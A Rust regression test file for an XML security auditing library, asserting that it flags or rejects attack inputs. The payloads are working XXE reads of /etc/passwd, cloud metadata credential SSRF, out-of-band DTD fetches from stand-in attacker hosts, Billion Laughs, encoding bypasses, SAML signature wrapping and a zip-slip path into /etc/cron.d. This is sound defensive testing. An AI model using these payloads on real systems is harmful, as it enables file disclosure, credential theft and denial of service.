// SPDX-License-Identifier: MIT OR Apache-2.0

//! OWASP XXE, XInclude, XSLT, encoding, ZIP, and XML Signature Wrapping (XSW) regression suite.

#[cfg(feature = "zip")]
mod common;

use sorane_gov_xml::{
    DoctypePolicy, SecurityFindingCode, SecuritySeverity, XmlParseOptions, XmlSecurityAuditOptions,
    audit_xml_security, audit_xml_security_with_options, inspect_with_options,
};

#[test]
fn detects_classic_xxe_and_strict_parser_rejects() {
    let payload = br#"<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<foo>&xxe;</foo>"#;

    let report = audit_xml_security(payload);
    assert!(!report.safe);
    assert!(report.blocked_by_strict_parser);
    assert!(report.has_critical());
    let codes: Vec<_> = report.findings.iter().map(|f| f.code).collect();
    assert!(codes.contains(&SecurityFindingCode::DoctypeInternalSubset));
    assert!(codes.contains(&SecurityFindingCode::ExternalEntityDeclaration));

    let res = inspect_with_options(
        payload,
        XmlParseOptions::default().with_doctype_policy(DoctypePolicy::RejectAll),
    );
    assert!(res.is_err(), "strict parser must reject classic XXE");
}

#[test]
fn detects_cloud_metadata_ssrf_xxe() {
    let payload = br#"<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE req [
  <!ENTITY ssrf SYSTEM "http://169.254.169.254/latest/meta-data/iam/security-credentials/">
]>
<req>&ssrf;</req>"#;

    let report = audit_xml_security(payload);
    assert!(!report.safe);
    assert!(report.blocked_by_strict_parser);
    assert!(
        report
            .findings
            .iter()
            .any(|f| f.code == SecurityFindingCode::ExternalEntityDeclaration
                && f.severity == SecuritySeverity::Critical)
    );
}

#[test]
fn detects_blind_oob_parameter_entity() {
    let payload = br#"<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY % file SYSTEM "file:///etc/hostname">
  <!ENTITY % dtd SYSTEM "https://attacker.invalid/evil.dtd">
  %dtd;
]>
<foo/>"#;

    let report = audit_xml_security(payload);
    assert!(!report.safe);
    assert!(report.blocked_by_strict_parser);
    let codes: Vec<_> = report.findings.iter().map(|f| f.code).collect();
    assert!(codes.contains(&SecurityFindingCode::ParameterEntityDeclaration));
    assert!(codes.contains(&SecurityFindingCode::ExternalEntityDeclaration));
}

#[test]
fn detects_external_doctype_without_internal_subset() {
    let payload = br#"<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE root SYSTEM "https://attacker.invalid/external.dtd">
<root>ok</root>"#;

    let report = audit_xml_security(payload);
    assert!(!report.safe);
    assert!(report.blocked_by_strict_parser);
    assert!(
        report
            .findings
            .iter()
            .any(|f| f.code == SecurityFindingCode::DoctypeExternalSystem)
    );
}

#[test]
fn detects_billion_laughs_entity_expansion() {
    let payload = br#"<?xml version="1.0"?>
<!DOCTYPE lolz [
  <!ENTITY lol "lol">
  <!ENTITY lol2 "&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;">
  <!ENTITY lol3 "&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;">
  <!ENTITY lol4 "&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;">
]>
<lolz>&lol4;</lolz>"#;

    let report = audit_xml_security(payload);
    assert!(!report.safe);
    assert!(report.blocked_by_strict_parser);
    assert!(
        report
            .findings
            .iter()
            .any(|f| f.code == SecurityFindingCode::EntityExpansionRisk)
    );

    let res = inspect_with_options(
        payload,
        XmlParseOptions::default().with_doctype_policy(DoctypePolicy::RejectAll),
    );
    assert!(res.is_err(), "strict parser must reject Billion Laughs");
}

#[test]
fn detects_utf16le_and_utf16be_xxe_bypasses() {
    let xml = r#"<?xml version="1.0" encoding="UTF-16"?><!DOCTYPE a [<!ENTITY x SYSTEM "file:///etc/passwd">]><a>&x;</a>"#;
    let mut utf16le = vec![0xFF, 0xFE];
    for u in xml.encode_utf16() {
        utf16le.extend_from_slice(&u.to_le_bytes());
    }
    let mut utf16be = vec![0xFE, 0xFF];
    for u in xml.encode_utf16() {
        utf16be.extend_from_slice(&u.to_be_bytes());
    }

    for bytes in [utf16le, utf16be] {
        let report = audit_xml_security(&bytes);
        assert!(!report.safe);
        assert!(report.blocked_by_strict_parser);
        assert!(
            report
                .findings
                .iter()
                .any(|f| f.code == SecurityFindingCode::ExternalEntityDeclaration)
        );
    }
}

#[test]
fn detects_utf7_encoding_bypass() {
    let declared = br#"<?xml version="1.0" encoding="utf-7"?><root/>"#;
    let r1 = audit_xml_security(declared);
    assert!(
        r1.findings
            .iter()
            .any(|f| f.code == SecurityFindingCode::UnsafeXmlEncoding)
    );

    let shifted = b"+ADw-?xml version=+ACI-1.0+ACI-?+AD4-+ADw-root/+AD4-";
    let r2 = audit_xml_security(shifted);
    assert!(
        r2.findings
            .iter()
            .any(|f| f.code == SecurityFindingCode::UnsafeXmlEncoding)
    );
}

#[test]
fn detects_xinclude_external_schema_location_and_stylesheet_pi() {
    let payload = br#"<?xml version="1.0" encoding="UTF-8"?>
<?xml-stylesheet type="text/xsl" href="https://evil.invalid/steal.xsl"?>
<root xmlns:xi="http://www.w3.org/2001/XInclude"
      xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance"
      xsi:schemaLocation="urn:example https://evil.invalid/schema.xsd">
  <xi:include href="file:///etc/passwd" parse="text"/>
</root>"#;

    let report = audit_xml_security(payload);
    assert!(!report.safe);
    let codes: Vec<_> = report.findings.iter().map(|f| f.code).collect();
    assert!(codes.contains(&SecurityFindingCode::ExternalStylesheetPi));
    assert!(codes.contains(&SecurityFindingCode::XIncludeDirective));
    assert!(codes.contains(&SecurityFindingCode::ExternalSchemaLocation));

    let no_schema = audit_xml_security_with_options(
        payload,
        &XmlSecurityAuditOptions::default().with_check_external_schema_location(false),
    );
    assert!(
        !no_schema
            .findings
            .iter()
            .any(|f| f.code == SecurityFindingCode::ExternalSchemaLocation)
    );
}

#[test]
fn detects_xslt_external_document_include_and_script_extensions() {
    let payload = br#"<?xml version="1.0" encoding="UTF-8"?>
<xsl:stylesheet version="1.0"
  xmlns:xsl="http://www.w3.org/1999/XSL/Transform"
  xmlns:msxsl="urn:schemas-microsoft-com:xslt"
  xmlns:java="http://xml.apache.org/xalan/java">
  <xsl:include href="https://evil.invalid/evil.xsl"/>
  <msxsl:script language="JScript" implements-prefix="user">function f() {}</msxsl:script>
  <xsl:template match="/">
    <out><xsl:value-of select="document('http://169.254.169.254/latest/meta-data/')"/></out>
  </xsl:template>
</xsl:stylesheet>"#;

    let report = audit_xml_security(payload);
    assert!(!report.safe);
    assert!(report.has_critical());
    let codes: Vec<_> = report.findings.iter().map(|f| f.code).collect();
    assert!(codes.contains(&SecurityFindingCode::XsltExternalDocument));
    assert!(codes.contains(&SecurityFindingCode::XsltScriptExtension));
}

#[test]
fn detects_saml_xsw_and_duplicate_id_attributes() {
    let saml_xsw = br#"<?xml version="1.0" encoding="UTF-8"?>
<samlp:Response xmlns:samlp="urn:oasis:names:tc:SAML:2.0:protocol"
                xmlns:saml="urn:oasis:names:tc:SAML:2.0:assertion"
                xmlns:ds="http://www.w3.org/2000/09/xmldsig#">
  <saml:Assertion ID="a1"><ds:Signature/></saml:Assertion>
  <saml:Assertion ID="a1"/>
</samlp:Response>"#;

    let report = audit_xml_security(saml_xsw);
    assert!(!report.safe);
    let codes: Vec<_> = report.findings.iter().map(|f| f.code).collect();
    assert!(codes.contains(&SecurityFindingCode::DuplicateIdAttribute));
    assert!(codes.contains(&SecurityFindingCode::SignatureWrappingRisk));
}

#[test]
fn ignores_entity_syntax_inside_comments_and_cdata_and_accepts_benign_xml() {
    let benign = br#"<?xml version="1.0" encoding="UTF-8"?>
<!-- <!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]> -->
<Doc>
  <Note><![CDATA[Example syntax: <!ENTITY xxe SYSTEM "file:///etc/passwd">]]></Note>
  <Amount>12500</Amount>
</Doc>"#;

    let report = audit_xml_security(benign);
    assert!(report.safe, "unexpected findings: {:?}", report.findings);
    assert!(!report.blocked_by_strict_parser);
    assert!(report.findings.is_empty());
}

#[test]
fn enforces_input_size_limit() {
    let opts = XmlSecurityAuditOptions::default().with_max_bytes(16);
    let report = audit_xml_security_with_options(b"<root>0123456789abcdef</root>", &opts);
    assert!(!report.safe);
    assert!(report.blocked_by_strict_parser);
    assert_eq!(
        report.findings[0].code,
        SecurityFindingCode::InputSizeLimitExceeded
    );
}

#[cfg(feature = "signature-verification")]
#[test]
fn signature_verification_rejects_xxe_payload() {
    let payload = br#"<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<Doc><Signature xmlns="http://www.w3.org/2000/09/xmldsig#"/></Doc>"#;

    assert!(sorane_gov_xml::verify_xml_signatures(payload).is_err());
}

#[cfg(feature = "xslt")]
#[test]
fn xslt_engine_rejects_xxe_and_external_document() {
    use sorane_gov_xml::{PureRustXslt1Engine, XsltEngine, XsltOptions};

    let xxe_xml =
        r#"<?xml version="1.0"?><!DOCTYPE a [<!ENTITY x SYSTEM "file:///etc/passwd">]><a>&x;</a>"#;
    let simple_xsl = r#"<xsl:stylesheet version="1.0" xmlns:xsl="http://www.w3.org/1999/XSL/Transform"><xsl:template match="/"><ok/></xsl:template></xsl:stylesheet>"#;
    assert!(
        PureRustXslt1Engine::new()
            .transform(xxe_xml, simple_xsl, None, &XsltOptions::default())
            .is_err()
    );

    let ssrf_xsl = r#"<xsl:stylesheet version="1.0" xmlns:xsl="http://www.w3.org/1999/XSL/Transform"><xsl:template match="/"><out><xsl:value-of select="document('http://169.254.169.254/latest/meta-data/')"/></out></xsl:template></xsl:stylesheet>"#;
    let out =
        PureRustXslt1Engine::new().transform("<root/>", ssrf_xsl, None, &XsltOptions::default());
    // Either rejected or produces empty value without network I/O.
    if let Ok(result) = out {
        assert!(!result.content.contains("169.254.169.254"));
    }
}

#[cfg(feature = "zip")]
mod zip_audit {
    use super::common;

    use sorane_gov_xml::{SecurityFindingCode, audit_zip_security};

    #[test]
    fn detects_xxe_inside_ooxml_or_zip_package() {
        let xxe = br#"<?xml version="1.0"?><!DOCTYPE d [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><d>&xxe;</d>"#;
        let zip = common::build_zip(&[(b"word/document.xml", true, xxe)]);
        let report = audit_zip_security(&zip);
        assert!(!report.safe);
        assert!(report.blocked_by_strict_parser);
        assert!(report.findings.iter().any(|f| {
            f.code == SecurityFindingCode::ExternalEntityDeclaration
                && f.location
                    .as_deref()
                    .is_some_and(|l| l.starts_with("word/document.xml:"))
        }));
    }

    #[test]
    fn detects_zip_slip_entry_path() {
        let zip = common::build_zip(&[(b"../../etc/cron.d/pwn", false, b"x")]);
        let report = audit_zip_security(&zip);
        assert!(!report.safe);
        assert!(
            report
                .findings
                .iter()
                .any(|f| f.code == SecurityFindingCode::ZipEntryUnsafePath)
        );
    }
}
